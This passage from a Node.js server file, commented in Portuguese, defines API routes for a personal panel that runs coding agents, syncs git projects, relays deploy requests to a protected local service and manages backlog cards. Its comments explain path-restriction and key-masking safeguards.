    /* Este handler não é async, então `await` solto aqui quebra o arquivo
       inteiro: aconteceu hoje mais cedo, com `SyntaxError: Unexpected reserved
       word`, e o painel ficou reiniciando em laço. */
    const buscar = url.searchParams.get('buscar') === '1'
    sincronia
      .then((S) => S.estadoDeVarios(findProjects().filter(S.ehRepo), { buscar }))
      .then((lista) => send(res, 200, { projetos: lista, consultado: buscar, at: Date.now() }))
      .catch((e) => send(res, 500, { error: String(e.message || e) }))
    return
  }

  if (url.pathname === '/api/sincronia/acao' && req.method === 'POST') {
    /* `comCorpoAsync` porque estas ações demoram: um envio com gate pode levar
       minutos, e o `comCorpo` comum devolveria antes de terminar. */
    return comCorpoAsync(req, res, 4e3, async ({ projeto, acao, semGate }) => {
      const S = await sincronia
      const dir = findProjects().filter(S.ehRepo).find((p) => path.basename(p) === projeto)
      if (!dir) return { erro: `não achei o projeto "${projeto}"` }
      if (!['puxar', 'enviar', 'tudo'].includes(acao)) return { erro: 'ação precisa ser puxar, enviar ou tudo' }
      const r = acao === 'puxar' ? await S.puxar(dir)
        : acao === 'enviar' ? await S.enviar(dir, { semGate: Boolean(semGate) })
          : await S.sincronizar(dir, { semGate: Boolean(semGate) })
      return { resultado: r }
    })
  }

  if (url.pathname === '/api/tela') {
    if (req.method === 'POST') {
      return comCorpo(req, res, 4e3, ({ chave, aberto, valor }) => {
        /* CC-309: `valor` numérico entra para a largura da barra lateral, que
           é estado de tela como os outros e não tinha onde morar. Sem ele, o
           painel gravaria `true` e a largura voltaria sempre no padrão. */
        const r = setTelaAberto(chave, (typeof valor === 'number' || typeof valor === 'string') ? valor : aberto)
        /* LANÇA em vez de devolver `{erro}`: `comCorpo` carimba `ok: true` em
           tudo que ele retorna, então a recusa sairia como sucesso com um erro
           pendurado do lado. Lançando, a resposta é 400 com `ok: false`, que é
           o que "falhar em voz alta" quer dizer aqui. */
        if (r.erro) throw new Error(r.erro)
        return r
      })
    }
    return send(res, 200, { aberto: lerTelaAberto(), at: Date.now() })
  }

  /* ==================== O GATE: a conversa é do painel ====================
   *
   * Ele fala com Claude Code, opencode e agy numa conversa só, e troca de agente
   * no meio dela. O histórico, as regras e o estado do projeto ficam AQUI, e por
   * isso o agente novo continua de onde o anterior parou.
   *
   * As rotas são casca fina de propósito: quem guarda é `gate.mjs`, quem chama
   * agente é `gateAgentes.mjs`, quem monta o contexto é `gatePacote.mjs`, e quem
   * sabe a ordem é `gateTurno.mjs`.
   *
   * **A resposta NUNCA é esperada dentro da requisição.** Ela leva minutos, e o
   * navegador dele penduraria: no telefone, na rua, isso é a tela morrendo. O
   * POST devolve assim que o agente sobe, e a tela lê o que já foi gravado.
   */
  if (url.pathname === '/api/gate/conversas') {
    return send(res, 200, { conversas: listarGate(), at: Date.now() })
  }

  /* CC-276: o modo de trabalho do projeto desta conversa, para trocar sem sair
     dela. Pedido dele: *"poder mudar o framework ali pelo chat"*.
     Só LÊ: a troca continua indo pela rota que já existe, para não haver dois
     caminhos gravando a mesma coisa de jeitos diferentes. */
  if (url.pathname === '/api/gate/modo') {
    const cwd = url.searchParams.get('cwd')
    if (!cwd) return send(res, 400, { erro: 'preciso da pasta do projeto' })
    /* Caminho de outra máquina não resolve aqui, e resolver por engano é como o
       backlog de um projeto vira o de outro sem erro nenhum. */
    if (deOutraMaquinaGate(cwd)) return send(res, 200, { existe: false, deOutraMaquina: true })
    try {
      /* `retratoFramework` já monta tudo o que a tela de framework usa: o modo
         de agora, o título legível, os modos possíveis e os perfis. Montar de
         novo aqui daria duas contas para a mesma coisa, que é como as duas
         telas passariam a discordar. */
      return send(res, 200, retratoFramework(path.resolve(cwd)))
    } catch (e) {
      /* Falha de leitura diz que falhou, nunca vira "não tem framework": os
         dois pareceriam iguais na tela e são opostos. */
      return send(res, 200, { erro: String(e.message || e) })
    }
  }

  /* Os modelos de cada agente. Rota própria e não dentro da lista de conversas:
     ela pergunta ao binário de dois deles, leva segundos na primeira vez, e a
     lista de conversas é pedida a cada dois segundos. */
  /* 01/10, pedido dele: as APIs de IA (pagas e gratuitas). A chave nunca volta
     para a tela: só "tem chave" e os 4 últimos caracteres. */
  if (url.pathname === '/api/ia/provedores') {
    if (req.method !== 'POST') return import('./provedoresIA.mjs').then((IA) => send(res, 200, { provedores: IA.listar() })).catch((e) => send(res, 500, { erro: String(e.message || e) }))
    return comCorpoAsync(req, res, 4e3, async ({ acao, id, chave }) => {
      const IA = await import('./provedoresIA.mjs')
      const { esquecerModelos } = await import('./gateAgentes.mjs')
      if (acao === 'salvar') { const r = IA.salvarChave(String(id || ''), chave); esquecerModelos('api'); esquecerModelos('opencode'); return { ...r, teste: await IA.testar(String(id)) } }
      if (acao === 'remover') { esquecerModelos('api'); esquecerModelos('opencode'); return IA.removerChave(String(id || '')) }
      if (acao === 'testar') return IA.testar(String(id || ''))
      return { ok: false, erro: 'ação desconhecida' }
    })
  }
  if (url.pathname === '/api/gate/modelos') {
    /* CC-710: cada modelo leva a descrição de uso (o "i" da barra lateral); o
       que não tem descrição vai com `info: null`, e a tela diz que não tem. */
    return todosOsModelosGate()
      .then((modelos) => {
        const comInfo = {}
        for (const [ag, v] of Object.entries(modelos || {})) {
          comInfo[ag] = { ...v, modelos: (v.modelos || []).map((m) => ({ ...m, info: INFO_MODELOS[m.id] || null })), esforcoInfo: INFO_ESFORCO[ag] || null }
        }
        send(res, 200, { modelos: comInfo, at: Date.now(), infoData: INFO_MODELOS_DATA })
      })
      .catch((e) => send(res, 200, { modelos: {}, erro: String(e.message || e) }))
  }

  if (url.pathname === '/api/gate/conversa') {
    const id = url.searchParams.get('id')
    const c = id ? conversaAoVivoGate(id) : null
    if (!c) return send(res, 404, { erro: 'conversa não encontrada' })
    /* CC-723: a pergunta e a permissão em aberto desta conversa, para a
       própria tela do Coderoom mostrar os botões, e não só Sessões. */
    let pedidos = []
    try { pedidos = lerPedidosDoGancho().filter((p) => p.coderoom === id) } catch { /* sem pedidos, a conversa segue */ }
    // CC-807: o endereço de teste do projeto, para a tela mostrar o link ("como eu testo?")
    let testedevoo = null
    try { testedevoo = enderecoDeGate(c.cabecalho?.cwd) } catch { /* sem endereço, sem link */ }
    // CC-1043: quantas falas dele esperam o turno em curso terminar (saem sozinhas quando ele acabar)
    let naFila = 0
    try { naFila = naFilaDeGate(c) } catch { /* sem fila, a conversa segue */ }
    return send(res, 200, { ...c, pedidos, testedevoo, naFila })
  }

  if (url.pathname === '/api/gate/nova' && req.method === 'POST') {
    return comCorpo(req, res, 4e3, ({ projeto, cwd, titulo }) => {
      /* A pasta é obrigatória e recusada fora da base de projetos. **Esta é a
         trava principal do recurso inteiro**: ele autorizou o agente a agir
         livre, e uma conversa apontada para o lugar errado seria comando
         arbitrário na pasta errada. Sem `cwd`, cai na pasta do próprio painel,
         que é conhecida e está dentro da base. */
      /* CC-326: era `process.cwd()`, e isso abria a pasta pessoal INTEIRA.
       *
       * O comentário abaixo dizia que sem `cwd` a conversa cai "na pasta do
       * próprio painel, que é conhecida e está dentro da base". A frase é
       * verdadeira quando alguém roda `node cc.mjs` de dentro do repositório, e
       * FALSA em produção: o serviço do sistema sobe a partir de
       * `/home/claudedev`, medido em 22/08. Então `ehOPainel` passava a valer
       * para a casa inteira, com `.ssh`, `.claude` e os arquivos de senha do
       * cockpit dentro dela, e uma conversa sem pasta ganhava tudo isso.
       *
       * `RAIZ_DO_PAINEL` sai do caminho DESTE arquivo, então não depende de
       * onde alguém chamou o processo. Achado indo conferir outra coisa: uma
       * conversa real na lista dele estava com `cwd: /home/claudedev`. */
      const alvo = path.resolve(cwd || RAIZ_DO_PAINEL)
      /* `projectsBase()` é a mesma conta que o resto do painel usa, e ela é
         descoberta, nunca caminho fixo de máquina. Quando a descoberta falha,
         a pasta do próprio painel ainda vale: ela é conhecida e é um projeto
         dele. O que nunca vale é uma pasta arbitrária. */
      let base = null
      try { base = path.resolve(projectsBase() || '') } catch { base = null }
      const dentroDaBase = base && (alvo === base || alvo.startsWith(base + path.sep))
      const ehOPainel = alvo === path.resolve(RAIZ_DO_PAINEL)
      /* CC-1068, 20/10: a obra do arquiteto em projeto "no ar" roda numa cópia (git worktree) em
         ~/.local/share/agent-cockpit/copias, criada pelo próprio cockpit (copiaIsolada). Recusada aqui, toda obra
         morria antes de começar ("3 pedidos aprovados, 0 tentativas", medido no ecommerce). Vale SÓ essa pasta,
         e só uma cópia que é worktree de verdade (tem .git), nunca a base nem pasta arbitrária. */
      const copias = path.resolve(process.env.CC_ARQUITETO_COPIAS || path.join(os.homedir(), '.local', 'share', 'agent-cockpit', 'copias'))
      const ehCopia = alvo.startsWith(copias + path.sep) && path.dirname(alvo) === copias && fs.existsSync(path.join(alvo, '.git'))
      if (!dentroDaBase && !ehOPainel && !ehCopia) throw new Error(`a pasta ${alvo} está fora da base de projetos`)
      return criarGate({ titulo, projeto: projeto || path.basename(alvo), cwd: alvo })
    })
  }

  if (url.pathname === '/api/gate/mensagem' && req.method === 'POST') {
    /* 100 KB: ele dita mensagem longa por voz, e cortar o pedido dele calado
       seria a pior forma de economizar. */
    return comCorpoAsync(req, res, 1e5, async ({ id, texto, agente, modelo, esforco, anexos, revisar }) => {
      if (!id || !String(texto || '').trim()) throw new Error('preciso da conversa e do texto')
      /* CC-867: na conversa do arquiteto, o que ele escreve responde a pergunta
         aberta (a entrevista tem pergunta sem botão). Sem pergunta aberta, segue
         para o agente como qualquer conversa. */
      const cab = lerCabecalhoGate(id)
      if (cab?.cwd && String(cab.titulo || '').startsWith('Arquiteto · ')) {
        const Ar = await import('./arquiteto.mjs')
        const Bk = await import('./backlog.mjs')
        const aberta = Ar.perguntaAberta(Bk.ler(Bk.caminhoPadrao(cab.cwd)).itens)
        if (aberta) return responderArquiteto(id, aberta.id, texto)
        /* 07/10: sem pergunta aberta, o texto dele ia para o agente padrão da conversa (agy), que trabalhava no projeto
           AO MESMO TEMPO que a obra do maestro. A conversa do arquiteto não tem agente livre: "continuar" faz o arquiteto
           seguir; qualquer outra coisa vira pedido dele no backlog, e o arquiteto segue a partir dele. */
        return seguirArquiteto(id, cab.cwd, String(texto))
      }
      return responderGate(id, {
        texto: String(texto), agente: agente || 'agy',
        modelo: modelo || null, esforco: esforco || null,
        anexos: Array.isArray(anexos) ? anexos : [],
        /* CC-701: a revisão em dupla, só quando ele pede. */
        revisar: revisar === true,
      })
    })
  }

  /* CC-1061: terminal da VPS em forma de chat (sessão tmux própria). POST já passa
     por `pedidoDeFora` no topo; o corpo é pequeno de propósito. */
  if (url.pathname.startsWith('/api/shell/')) {
    const rota = url.pathname.slice('/api/shell/'.length)
    const responderJson = (p) => p.then((r) => send(res, 200, r), (e) => send(res, 500, { ok: false, erro: String(e.message || e) }))
    if (req.method === 'GET' && rota === 'estado') return responderJson(shellChat.estado())
    if (req.method === 'GET' && rota === 'recentes') return send(res, 200, { ok: true, comandos: shellChat.recentes() })
    if (req.method === 'GET' && rota === 'andamento') return responderJson(shellChat.andamento(url.searchParams.get('id') || ''))
    if (req.method === 'POST' && rota === 'rodar') return comCorpoAsync(req, res, 4e3, ({ comando }) => shellChat.rodar(comando))
    if (req.method === 'POST' && rota === 'responder') return comCorpoAsync(req, res, 2e3, ({ texto, senha }) => shellChat.responder(texto, !!senha))
    if (req.method === 'POST' && rota === 'tecla') return comCorpoAsync(req, res, 1e3, ({ tecla }) => shellChat.tecla(tecla))
  }

  /* CC-556: responder pelo painel a pergunta que o agente fez. A peça confere
     três vezes antes e depois (transcrito pendente, pergunta na tela, resposta
     gravada) e devolve `ok: false` com o motivo, nunca finge. */
  if (url.pathname === '/api/decisao/responder' && req.method === 'POST') {
    return comCorpoAsync(req, res, 2e4, async ({ conversa, id, respostas }) => {
      const r = await responderDecisao({ conversa, id, respostas })
      // CC-582: o histórico registra que esta foi respondida pelo painel.
      if (r && r.ok) marcarRespondidaHist(String(conversa || '').slice(0, 8))
      return r
    })
  }
  /* CC-609: permitir uma vez ou negar o pedido de permissão do terminal. */
  if (url.pathname === '/api/decisao/permitir' && req.method === 'POST') {
    return comCorpoAsync(req, res, 1e3, async ({ conversa, id, decisao }) => {
      /* CC-735: pedido de outra máquina (`remoto:<máquina>:<id>`) vira ordem na
         fila dela; chega lá na próxima carona, em até ~2 s. */
      const rem = /^remoto:([^:]{1,60}):(.+)$/.exec(String(id || ''))
      if (rem) return pedirPermissao({ paraMaquina: rem[1], idGancho: rem[2], decisao, de: origemLocal(readConfig())?.nome || null })
      /* CC-739: pasta fora do projeto que o opencode do Coderoom quis. Não há
         processo esperando: o painel libera na conversa e reenvia. */
      if (String(id || '').startsWith('gancho:') && ['sim', 'nao'].includes(decisao)) {
        const lp = liberarPastaGate(String(id).slice(7), decisao === 'sim')
        if (lp) return lp
      }
      const r = await permitirSessao({ conversa, id, decisao })
      if (r && r.ok) marcarRespondidaHist(String(conversa || '').slice(0, 8))
      return r
    })
  }
  /* CC-789: o Cockpit só PEDE o deploy e lê o andamento. Quem executa é o lado
     protegido (root, 127.0.0.1:5193), e só depois do código do autenticador
     digitado na página DELE, /deploy-seguro/. Sem o lado protegido instalado,
     responde `instalado: false` e a tela não mostra o botão. */
  if (url.pathname.startsWith('/api/deploy/')) {
    const ponte = (rota, op = {}) => fetch('http://127.0.0.1:5193' + rota, { ...op, signal: AbortSignal.timeout(8000) })
      .then(async (r) => ({ status: r.status, corpo: await r.json() }))
    if (url.pathname === '/api/deploy/estado' && req.method === 'GET') {
      return Promise.all([ponte('/api/alvos'), ponte('/api/pedidos')])
        .then(([a, p]) => {
          // só conta como instalado se a resposta tem o formato dele (a 5190 era de outro programa)
          if (!Array.isArray(a.corpo) || !Array.isArray(p.corpo?.pedidos)) throw new Error('não é o lado protegido')
          send(res, 200, { instalado: true, alvos: a.corpo, pedidos: p.corpo.pedidos, historico: p.corpo.historico || [] })
        })
        .catch(() => send(res, 200, { instalado: false, alvos: [], pedidos: [], historico: [] }))
    }
    /* Escolha dele em 30/09: o código é digitado no próprio cartão. O Cockpit
       só repassa; quem confere o código, bloqueia e publica é o lado protegido. */
    if ((url.pathname === '/api/deploy/confirmar' || url.pathname === '/api/deploy/recusar') && req.method === 'POST') {
      return comCorpoAsync(req, res, 1e3, async ({ id, codigo }) => {
        if (!/^[0-9a-f]{6,24}$/.test(String(id || ''))) return { ok: false, msg: 'pedido inválido' }
        try { const r = await ponte(url.pathname.replace('/api/deploy/', '/api/'), { method: 'POST', headers: { 'content-type': 'application/json' }, body: JSON.stringify({ id, codigo: String(codigo || '').slice(0, 8) }) }); return r.corpo } catch { return { ok: false, msg: 'o lado protegido do deploy não respondeu' } }
      })
    }
    // descoberta e cadastro: o Cockpit só repassa; quem valida e confere o código é o lado protegido
    if (url.pathname === '/api/deploy/sugestoes' && req.method === 'GET') {
      return ponte('/api/sugestoes').then((r) => send(res, 200, r.corpo)).catch(() => send(res, 200, { sugestoes: [], repos: [] }))
    }
    if (url.pathname === '/api/deploy/cadastrar' && req.method === 'POST') {
      return comCorpoAsync(req, res, 8e3, async (d) => {
        try { const r = await ponte('/api/cadastrar', { method: 'POST', headers: { 'content-type': 'application/json' }, body: JSON.stringify({ codigo: String(d.codigo || '').slice(0, 8), alvo: d.alvo || {} }) }); return r.corpo } catch { return { ok: false, msg: 'o lado protegido do deploy não respondeu' } }
      })
    }
    if (url.pathname === '/api/deploy/pedir' && req.method === 'POST') {
      return comCorpoAsync(req, res, 1e3, async ({ alvo }) => {
        if (!/^[a-z0-9-]{2,40}$/.test(String(alvo || ''))) return { ok: false, erro: 'alvo inválido' }
        try { const r = await ponte('/api/pedir', { method: 'POST', headers: { 'content-type': 'application/json' }, body: JSON.stringify({ alvo, de: 'cockpit' }) }); return r.corpo } catch { return { ok: false, erro: 'o lado protegido do deploy não respondeu: está instalado?' } }
      })
    }
  }
  /* CC-757: trocar modelo e esforço da sessão pelo cartão. As listas são
     conferidas de novo dentro de `trocarConfig`. Só sessão deste terminal. */
  if (url.pathname === '/api/decisao/config' && req.method === 'POST') {
    return comCorpoAsync(req, res, 1e3, async ({ conversa, modelo, esforco }) => trocarConfig({ conversa: String(conversa || '').slice(0, 80), modelo: modelo || null, esforco: esforco || null }))
  }
  /* CC-909 (#cartas): a explicação longa de uma opção curta, escrita pelo AGY. */
  if (url.pathname === '/api/cartas/explicar' && req.method === 'POST') {
    return comCorpoAsync(req, res, 4e3, async (corpo) => {
      const [C, A] = await Promise.all([import('./cartas.mjs'), import('./resumoAgy.mjs')])
      return C.explicar(corpo, A)
    })
  }
  /* CC-936 (#explicacoes): o que é e o que muda de cada item, escrito pelo AGY uma vez e guardado.
     A tela manda os ids que está mostrando; o que falta entra na fila. Nunca por temporizador. */
  if (url.pathname === '/api/explicacoes' && req.method === 'POST') {
    return comCorpoAsync(req, res, 4e3, async ({ cwd, ids }) => {
      const dir = cwdDoProjeto(cwd, null)
      if (!dir) return { ok: false, erro: 'projeto não encontrado' }
      const X = await import('./explicaItem.mjs')
      return X.explicacoes(dir, (Array.isArray(ids) ? ids : []).map(String).filter((s) => /^[A-Z]{2,4}-\d{1,5}$/.test(s)).slice(0, 60))
    })
  }
  /* CC-911 (#cartas): os baralhos de `docs/cartas` dos projetos. Só raiz que o
     `findProjects` conhece; a tela entra na etapa D3b. */
  if (url.pathname === '/api/cartas' && req.method === 'GET') {
    return import('./cartas.mjs').then((C) => {
      const cwd = url.searchParams.get('cwd')
      if (cwd) {
        if (!findProjects().includes(cwd)) return send(res, 404, { error: 'projeto desconhecido' })
        return send(res, 200, { projetos: [{ raiz: cwd, decks: C.pendentes(cwd) }] })
      }
      /* ponytail: cache de 60 s para varrer todos os projetos; votar invalida. */
      if (global.__cartasCache && Date.now() - global.__cartasCache.em <= 60e3) return send(res, 200, { projetos: global.__cartasCache.projetos })
      /* CC-996: o baralho de design (telas desenhadas e o antes e depois das fotos do Coderoom) só era montado
         ao abrir a tela Design de cada projeto, e nada chegava no Tinder. Agora monta aqui, na mesma varredura. */
      return import('./designTelas.mjs').then(async (T) => {
        const raizes = findProjects()
        for (const raiz of raizes) { try { T.comparacaoNoDeck(raiz, await T.comparacao(raiz)) } catch { /* projeto sem telas nem fotos */ } }
        global.__cartasCache = { em: Date.now(), projetos: raizes.map((raiz) => ({ raiz, decks: C.pendentes(raiz) })).filter((p) => p.decks.length) }
        send(res, 200, { projetos: global.__cartasCache.projetos })
      })
    }).catch((e) => send(res, 500, { error: String(e.message || e) }))
  }
  if (url.pathname === '/api/cartas/votar' && req.method === 'POST') {
    return comCorpoAsync(req, res, 4e3, async ({ raiz, deck, carta, escolhas, nota }) => {
      if (!findProjects().includes(raiz)) return { ok: false, erro: 'projeto desconhecido' }
      const C = await import('./cartas.mjs')
      // CC-1124, passo 4: o cartão semanal das paradas recusa opções que se contradizem antes de votar, e aplica no backlog
      const r = deck === 'parados-da-semana'
        ? (await import('./cartaSemanal.mjs')).responder(raiz, String(carta || ''), escolhas, nota)
        // CC-1124, passo 6: o aviso de sprint que não cabe tira do sprint pelo comando do backlog
        : deck === 'sprint-que-nao-cabe' ? (await import('./avisoDeSprint.mjs')).responder(raiz, String(carta || ''), escolhas, nota)
        : C.votar(raiz, String(deck || ''), String(carta || ''), { escolhas, nota })
      if (r.ok) global.__cartasCache = null
      // CC-1095: no baralho das provas, o voto dele muda o estado do item no backlog
      if (r.ok && deck === 'provas-do-backlog') r.backlog = await (await import('./provaAutomatica.mjs')).aplicarVoto(raiz, String(carta), escolhas, nota)
      return { ok: !!r.ok, ...r }
    })
  }
  if (url.pathname === '/api/cartas/img' && req.method === 'GET') {
    return import('./cartas.mjs').then((C) => {
      const cwd = url.searchParams.get('cwd')
      const alvo = findProjects().includes(cwd) ? C.caminhoDaImagem(cwd, url.searchParams.get('arq')) : null
      if (!alvo) return send(res, 404, { error: 'arquivo não servido' })
      const tipo = { png: 'image/png', webp: 'image/webp', jpg: 'image/jpeg' }[alvo.split('.').pop().toLowerCase()]
      fs.readFile(alvo, (err, dado) => {
        if (err) return send(res, 404, { error: 'arquivo não servido' })
        res.writeHead(200, { 'content-type': tipo, 'content-security-policy': "default-src 'none'; style-src 'unsafe-inline'", 'cache-control': 'max-age=300' })
        res.end(dado)
      })
    }).catch((e) => send(res, 500, { error: String(e.message || e) }))
  }
  /* CC-737: ele corrige a etiqueta do agy (responder, testar, nada) com um toque. */
  if (url.pathname === '/api/sessao/etiqueta' && req.method === 'POST') {
    return comCorpoAsync(req, res, 1e3, async ({ k, etiqueta }) => {
      const R = await import('./resumoAgy.mjs')
      return R.corrigirEtiqueta(String(k || '').slice(0, 200), etiqueta) ? { ok: true } : { ok: false, erro: 'resumo não encontrado ou etiqueta inválida' }
    })
  }
  /* CC-983: resumo da sessão por nível, ou resposta a uma pergunta dele sobre ela. Só conversa desta máquina. */
  if (url.pathname === '/api/sessao/resumo' && req.method === 'POST') {
    return comCorpoAsync(req, res, 4e3, async ({ conversa, nivel, pergunta }) => {
      const R = await import('./resumoAgy.mjs')
      const r = R.pedirNivel({ conversa: String(conversa || '').slice(0, 60), nivel, pergunta })
      return r.erro && !r.k ? { ok: false, erro: r.erro } : { ok: !r.erro, ...r }
    })
  }
  /* CC-582: o histórico de decisões, de um projeto (pela chave) ou de todos. */
  /* CC-589: a última resposta inteira de uma sessão, para "ver resposta
     completa". Só desta máquina; o id é conferido em `falaCompleta`. */
  if (url.pathname === '/api/sessao/fala') {
    const ped = url.searchParams.get('conversa') || ''
    /* Conversa do coderoom: o histórico é o log do gate, não um `.jsonl` do
       Claude Code. O prefixo `gate:` é o que diz qual dos dois ler. */
    if (ped.startsWith(GATE_CONV)) {
      const u = ultimoDoAgenteGate(ped.slice(GATE_CONV.length))
      return send(res, u ? 200 : 404, u ? { texto: u.texto } : { erro: 'conversa do coderoom não encontrada nesta máquina' })
    }
    return import('./cockpit2.mjs').then((m) => {
      const f = m.falaCompleta(ped)
      send(res, f ? 200 : 404, f || { erro: 'conversa não encontrada nesta máquina' })
    }).catch((e) => send(res, 500, { erro: String(e.message || e) }))
  }
  /* CC-631: as últimas falas da conversa, para o modo lista da tela Sessões. */
  if (url.pathname === '/api/sessao/conversa') {
    const ped = url.searchParams.get('conversa') || ''
    if (ped.startsWith(GATE_CONV)) {
      const f = falasDeGate(ped.slice(GATE_CONV.length))
      return send(res, f ? 200 : 404, f ? { falas: f } : { erro: 'conversa do coderoom não encontrada nesta máquina' })
    }
    return import('./cockpit2.mjs').then((m) => {
      const r = m.conversaRecente(ped, { app: url.searchParams.get('app') === '1' })
      if (!r) {
        /* CC-1060: sessão de outra máquina que mora num terminal do painel de lá: o pacote dela traz o rabo da conversa. */
        const o = conversaDeOutraMaquina(ped)
        if (o) return send(res, 200, { falas: [], itens: o.itens, modelo: o.modelo, deOutraMaquina: o.maquina })
      }
      send(res, r ? 200 : 404, r || { erro: 'conversa não encontrada nesta máquina' })
    }).catch((e) => send(res, 500, { erro: String(e.message || e) }))
  }
  /* CC-1052: o rodapé da tela do terminal daquela conversa (modo, esforço, trabalhando, rascunho). */
  if (url.pathname === '/api/sessao/tela') {
    return telaDaConversa(url.searchParams.get('conversa') || '')
      .then((r) => send(res, 200, r)).catch((e) => send(res, 500, { ok: false, erro: String(e.message || e) }))
  }
  if (url.pathname === '/api/decisao/historico') {
    return send(res, 200, { itens: listarHistorico({ projeto: url.searchParams.get('projeto') || null }) })
  }
  /* 26/09, item 3 da Início: fechar um cartão (some até a sessão se mexer) e
     mandar mensagem livre para uma sessão parada. */
  if (url.pathname === '/api/decisao/fechar' && req.method === 'POST') {
    return comCorpo(req, res, 1e3, ({ id, marca }) => fecharDecisao({ id, marca }))
  }
  /* 26/09, tela Decisões item 4: reabrir o que ele fechou ou o que saiu pela
     idade. */
  if (url.pathname === '/api/decisao/reabrir' && req.method === 'POST') {
    return comCorpo(req, res, 1e3, ({ id, marca }) => reabrirDecisao({ id, marca }))
  }
  /* CC-630: "para depois" (guardar com a forma de voltar) e "trazer de volta". */
  if (url.pathname === '/api/decisao/depois' && req.method === 'POST') {
    return comCorpo(req, res, 1e3, ({ id, marca, modo }) => adiarDecisao({ id, marca, modo }))
  }
  if (url.pathname === '/api/decisao/trazer' && req.method === 'POST') {
    return comCorpo(req, res, 1e3, ({ id }) => trazerDecisao({ id }))
  }
  /* 26/09, item 8: "virar item" (aprova; a próxima sessão do projeto
     registra) e "descartar" (sai da fila e não volta). A raiz vem da tela, então
     só vale se for uma pasta de projeto de verdade dentro de `projetos/`. */
  if (url.pathname === '/api/ideias' && req.method === 'POST') {
    return comCorpoAsync(req, res, 2e4, async ({ acao, raiz, id, texto }) => {
      const { raizDoProjeto } = await import('./ideiasVarredura.mjs')
      if (!raiz || raizDoProjeto(raiz) !== raiz || !fs.existsSync(raiz)) return { ok: false, erro: 'pasta de projeto inválida' }
      const I = await import('./ideias.mjs')
      /* Ideia antiga da tela Ideias ainda não está na fila: entra primeiro,
         com o texto que a tela mandou, e só então recebe a decisão dele. */
      if (texto && !(I.lerFila(raiz).pendentes || []).some((p) => p.id === id)) {
        I.guardar(raiz, [{ texto }])
        if (I.idDe(texto) !== id) return { ok: false, erro: 'o texto não bate com a ideia' }
      }
      if (acao === 'aprovar') return I.aprovar(raiz, id)
      if (acao === 'descartar') return I.resolver(raiz, id)
      return { ok: false, erro: 'ação desconhecida' }
    })
  }
  /* A tela Ideias (26/09): todas, com o estado de cada uma. A primeira leitura
     custa uns 8s; depois vem do cache por tamanho de arquivo. */
  if (url.pathname === '/api/ideias/todas') {
    Promise.all([import('./ideiasVarredura.mjs'), import('./resumoAgy.mjs')])
      .then(([{ indice }, A]) => {
        /* CC-671: título e resumo curtos, feitos pelo agy em segundo plano. O
           que ainda não está pronto entra na fila, e a tela mostra o texto
           cortado até lá. */
        const ideias = indice().map((i) => {
          const k = 'ideia::' + i.raiz + '::' + i.id
          const r = A.obterTexto(k)
          if (!r) A.pedirTexto({ k, prompt: 'Esta é uma ideia que o dono de um projeto de software ditou, muitas vezes por voz (pode ter erro de fala). Escreva em português do Brasil, sem travessão, exatamente duas linhas, sem mais nada:\nTITULO: até 7 palavras, o assunto da ideia\nRESUMO: até 2 frases curtas, o que ele quer\nNão use ferramentas.\n\nIDEIA:\n' + String(i.texto || '').slice(0, 4000) })
          const t = r?.texto || ''
          return { ...i, titulo: (t.match(/TITULO:\s*(.+)/i) || [])[1]?.trim() || null, resumo: (t.match(/RESUMO:\s*([\s\S]+)/i) || [])[1]?.trim() || null, resumindo: r?.estado === 'resumindo' }
        })
        send(res, 200, { ideias, at: Date.now() })
      })
      .catch((e) => send(res, 500, { error: String(e.message || e) }))
    return
  }
  /* CC-530: o leitor do dia, de todos os projetos com backlog. */
  /* CC-857: a carga da máquina e se o painel está segurando agente novo. A tela mostra o aviso. */
  if (url.pathname === '/api/carga') {
    return import('./vigiaCarga.mjs').then((V) => send(res, 200, { ...V.retrato(), agora: os.loadavg()[0], nucleosAgora: os.cpus().length }))
  }
  if (url.pathname === '/api/leitor') {
    Promise.all([projetosDoLeitor(), import('./leitorDiario.mjs'), import('./parados.mjs'), import('./projetoRegistro.mjs'), import('./nomeProjeto.mjs')])
      // CC-522: junto vai a última leitura gravada sozinha de manhã
      .then(([projetos, LD, P, Reg, NP]) => {
        // CC-526: projeto ativo do registro, sem movimento há mais de 7 dias (git ou backlog)
        const pastas = findProjects()
        const lista = Reg.listar().filter((r) => r.ativo !== false).map((r) => {
          const raiz = Object.values(r.maquinas || {}).map((m) => m.raiz).find((x) => x && fs.existsSync(x))
            || pastas.find((x) => NP.mesmoProjeto(path.basename(x), r.nome))
          return { id: r.id, nome: r.nome, ativo: r.ativo, ultimoMovimento: raiz ? P.ultimoMovimentoDe(raiz) : null }
        })
        send(res, 200, { projetos, em: Date.now(), gravado: LD.ultima(), parados: P.projetosParados(lista), limiteDias: P.LIMITE_DIAS })
      })
      .catch((e) => send(res, 500, { error: String(e.message || e) }))
    return
  }
  /* CC-526: ele decide marcar um projeto parado como inativo (ou voltar a ativo). Só ele. */
  if (url.pathname === '/api/projeto/ativo' && req.method === 'POST') {
    return comCorpoAsync(req, res, 1e3, async ({ id, ativo }) => {
      const Reg = await import('./projetoRegistro.mjs')
      return Reg.atualizarDados(String(id || ''), { ativo: ativo !== false && ativo !== 'false' })
    })
  }
  /* CC-920 (#provas): as provas que esperam o olho dele viram cartas do Tinder, e ele aprova por
     cartão ou "todas as que vi" (a tela manda os ids que mostrou; o servidor valida cada um).
     Sem `cwd`: todos os projetos, com cache de 60 s. Pergunta de agente NÃO passa por aqui. */
  if (url.pathname === '/api/backlog/provas' && req.method === 'GET') {
    const cwd = url.searchParams.get('cwd')
    const todos = findProjects()
    if (cwd && !todos.includes(cwd)) return send(res, 404, { error: 'projeto desconhecido' })
    import('./provas.mjs').then((P) => send(res, 200, { ok: true, cartas: P.cartasDeProvas({ raizes: cwd ? [cwd] : todos }) }))
      .catch((e) => send(res, 500, { error: String(e.message || e) }))
    return
  }
  /* CC-958 (#lugar): o toque dele no Caminho muda o lugar de um item na fila. */
  if (url.pathname === '/api/backlog/lugar' && req.method === 'POST') {
    return comCorpoAsync(req, res, 2e3, async ({ cwd, id, onde }) => {
      const dir = cwdDoProjeto(cwd, null)
      if (!dir) throw new Error('projeto não encontrado')
      if (!/^[A-Z]{2,4}-\d{1,5}$/.test(String(id))) throw new Error('id fora do formato')
      const B = await import('./backlog.mjs')
      const i = B.porNoLugar(String(id), String(onde), {}, B.caminhoPadrao(dir))
      return { item: { id: i.id, estado: i.estado, lugar: B.lugarDe(i), lugarRot: B.rotuloDoLugar(i) } }
    })
  }
  /* CC-986: a área de ideias do Caminho. `projeto` é a mesma chave (cwd) da rota /api/caminho; a raiz sai de cwdDoProjeto,
